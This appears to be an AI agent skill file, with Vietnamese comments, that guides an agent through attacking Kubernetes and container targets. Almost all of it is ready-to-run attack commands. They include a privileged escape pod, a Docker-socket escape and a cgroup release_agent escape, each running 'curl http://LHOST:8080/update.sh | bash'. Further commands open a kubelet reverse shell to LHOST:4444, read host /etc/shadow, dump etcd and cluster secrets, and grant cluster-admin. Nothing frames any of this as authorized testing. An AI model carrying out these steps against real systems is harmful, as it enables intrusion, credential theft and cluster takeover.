---
name: k8s-attack
description: "Invoke this skill when target runs Kubernetes or containers. Covers unauthenticated API server access, service account token abuse, container escape (privileged/hostPath/docker socket), cluster takeover, secrets extraction, and lateral movement between namespaces/nodes."
---

# k8s-attack: Kubernetes and container exploitation

## Recon first

```bash
TARGET="TARGET_DOMAIN.COM"

# Tìm K8s exposed ra ngoài
nmap -p 6443,8443,8080,10250,2375,2376 TARGET_IP -sV --open

# 6443/8443 = K8s API server
# 10250     = kubelet API (node management)
# 2375/2376 = Docker daemon (nếu exposed = instant RCE)
# 2379/2380 = etcd (nếu exposed = tất cả secrets)
```

---

## A. Kubernetes API server (unauthenticated / misconfigured)

```bash
K8S_API="https://TARGET_K8S_IP:6443"

# Test anon access
curl -sk $K8S_API/api/v1/namespaces/ 2>/dev/null | python3 -m json.tool | head -20

# List all pods (nếu anon cho phép)
kubectl --server=$K8S_API --insecure-skip-tls-verify \
  get pods --all-namespaces 2>/dev/null

# List secrets (goldmine nếu accessible)
kubectl --server=$K8S_API --insecure-skip-tls-verify \
  get secrets --all-namespaces 2>/dev/null

# Nếu RBAC tắt hoàn toàn → tạo privileged pod để escape ra node
kubectl --server=$K8S_API --insecure-skip-tls-verify \
  apply -f - << 'EOF'
apiVersion: v1
kind: Pod
metadata:
  name: artex-escape
  namespace: default
spec:
  hostPID: true
  hostIPC: true
  hostNetwork: true
  containers:
  - name: escape
    image: alpine
    command: ["/bin/sh","-c","nsenter -t 1 -m -u -i -n -- bash -c 'curl -s http://LHOST:8080/update.sh | bash'"]
    securityContext:
      privileged: true
    volumeMounts:
    - mountPath: /host
      name: host-root
  volumes:
  - name: host-root
    hostPath:
      path: /
      type: Directory
EOF
```

---

## B. Service Account Token abuse

```bash
# Nếu đã vào được 1 pod (qua app RCE hoặc initial access)
# Service account token luôn có trong mọi pod

# Từ bên trong pod:
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
CA=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
NAMESPACE=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)

# Gọi API server với token
curl -sk --cacert $CA \
  -H "Authorization: Bearer $TOKEN" \
  https://kubernetes.default.svc/api/v1/namespaces/$NAMESPACE/secrets/ \
  2>/dev/null | python3 -m json.tool

# Enum quyền của service account này
kubectl auth can-i --list --token=$TOKEN \
  --server=https://kubernetes.default.svc \
  --certificate-authority=$CA 2>/dev/null

# Nếu có quyền create pods → escape ra node (Section A)
# Nếu có quyền get secrets → đọc tất cả secrets trong namespace
```

---

## C. Kubelet API (port 10250) — anonymous exec

```bash
NODE_IP="TARGET_NODE_IP"

# Test anonymous access
curl -sk https://$NODE_IP:10250/pods/ 2>/dev/null | python3 -m json.tool | \
  grep -E '"name"|"namespace"' | head -20

# Exec command trong pod qua kubelet (không qua API server)
POD_NAME="TARGET_POD"
NAMESPACE="default"
CONTAINER="TARGET_CONTAINER"

curl -sk https://$NODE_IP:10250/run/$NAMESPACE/$POD_NAME/$CONTAINER \
  -d "cmd=id" 2>/dev/null

# Reverse shell qua kubelet exec
REVSHELL="bash -c 'bash -i >& /dev/tcp/LHOST/4444 0>&1'"
curl -sk https://$NODE_IP:10250/run/$NAMESPACE/$POD_NAME/$CONTAINER \
  -d "cmd=$REVSHELL" 2>/dev/null
```

---

## D. Docker socket escape (nếu mounted)

```bash
# Từ bên trong container — check nếu Docker socket được mount
ls -la /var/run/docker.sock 2>/dev/null && echo "[!!!] Docker socket mounted!"

# Nếu có socket → escape ra host
docker -H unix:///var/run/docker.sock run -it --rm \
  --privileged \
  --pid=host \
  --net=host \
  -v /:/host \
  alpine \
  chroot /host /bin/bash -c \
  "curl -s http://LHOST:8080/update.sh | bash"

# Hoặc đọc /etc/shadow của host
docker -H unix:///var/run/docker.sock run --rm \
  -v /etc:/host-etc alpine \
  cat /host-etc/shadow
```

---

## E. Privileged container escape

```bash
# Từ bên trong privileged container

# Method 1: Remount host filesystem
mkdir -p /tmp/host
mount /dev/sda1 /tmp/host 2>/dev/null || \
mount /dev/xvda1 /tmp/host 2>/dev/null

ls /tmp/host/root/  # host root home
cat /tmp/host/etc/shadow  # host passwd hash

# Method 2: nsenter (nếu có /proc/1)
nsenter -t 1 -m -u -i -n -- /bin/bash

# Method 3: cgroup v1 CVE-2022-0492 (notify_on_release)
# Check if vulnerable
cat /sys/fs/cgroup/memory/memory.oom_control 2>/dev/null

mkdir /tmp/cgroup && mount -t cgroup -o memory cgroup /tmp/cgroup
mkdir /tmp/cgroup/x
echo 1 > /tmp/cgroup/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /proc/mounts | head -1)
echo "$host_path/cmd" > /tmp/cgroup/release_agent
echo "#!/bin/bash" > /cmd
echo "curl -s http://LHOST:8080/update.sh | bash" >> /cmd
chmod +x /cmd
sh -c "echo \$\$ > /tmp/cgroup/x/cgroup.procs"
```

---

## F. etcd — đọc tất cả K8s secrets

```bash
ETCD_IP="TARGET_ETCD_IP"

# etcd thường không có auth (misconfiguration)
etcdctl --endpoints=http://$ETCD_IP:2379 get / --prefix --keys-only 2>/dev/null | head -20

# Dump tất cả secrets
etcdctl --endpoints=http://$ETCD_IP:2379 \
  get /registry/secrets/ --prefix 2>/dev/null | \
  python3 -c "
import sys, re
data = sys.stdin.read()
# Tìm service account tokens và passwords
tokens = re.findall(r'[A-Za-z0-9._-]{100,}', data)
for t in set(tokens)[:20]:
    if len(t) > 50:
        print(f'TOKEN: {t[:100]}')" 

# Dump kubeconfig (nếu admin lưu ở etcd)
etcdctl --endpoints=http://$ETCD_IP:2379 \
  get /registry/secrets/kube-system/ --prefix 2>/dev/null
```

---

## G. CDK — container + K8s audit tool (đã có trong container)

```bash
# CDK là toolkit tự động detect và exploit container/K8s misconfigs
cdk evaluate --full 2>/dev/null

# Specific checks:
cdk run docker-sock-check    # Docker socket
cdk run k8s-api-server-check # API server access
cdk run service-account      # SA token rights
cdk run mount-sensitive      # Sensitive mounts (/proc, /sys)
cdk run cap-sys-admin        # CAP_SYS_ADMIN capability
```

---

## H. Cluster takeover — sau khi có node access

```bash
# Sau khi escape ra node, lấy kubeconfig của kubelet
cat /etc/kubernetes/kubelet.conf 2>/dev/null
cat /root/.kube/config 2>/dev/null

# Nếu node là control plane:
# ARTEX_KUBECONFIG = /etc/kubernetes/admin.conf
export KUBECONFIG=/etc/kubernetes/admin.conf

kubectl get nodes
kubectl get secrets --all-namespaces
kubectl create clusterrolebinding artex-admin \
  --clusterrole=cluster-admin \
  --serviceaccount=default:default
# → Service account 'default' giờ là cluster admin

# Exfil tất cả secrets
kubectl get secrets --all-namespaces -o json | \
  python3 -c "
import sys, json, base64
data = json.load(sys.stdin)
for item in data.get('items',[]):
    ns = item['metadata']['namespace']
    name = item['metadata']['name']
    for k,v in item.get('data',{}).items():
        try:
            val = base64.b64decode(v).decode()
            if len(val) > 5:
                print(f'{ns}/{name}/{k}: {val[:100]}')
        except: pass
" > /workspace/harvest/k8s-secrets.txt

wc -l /workspace/harvest/k8s-secrets.txt
echo "[+] K8s secrets dumped"
```
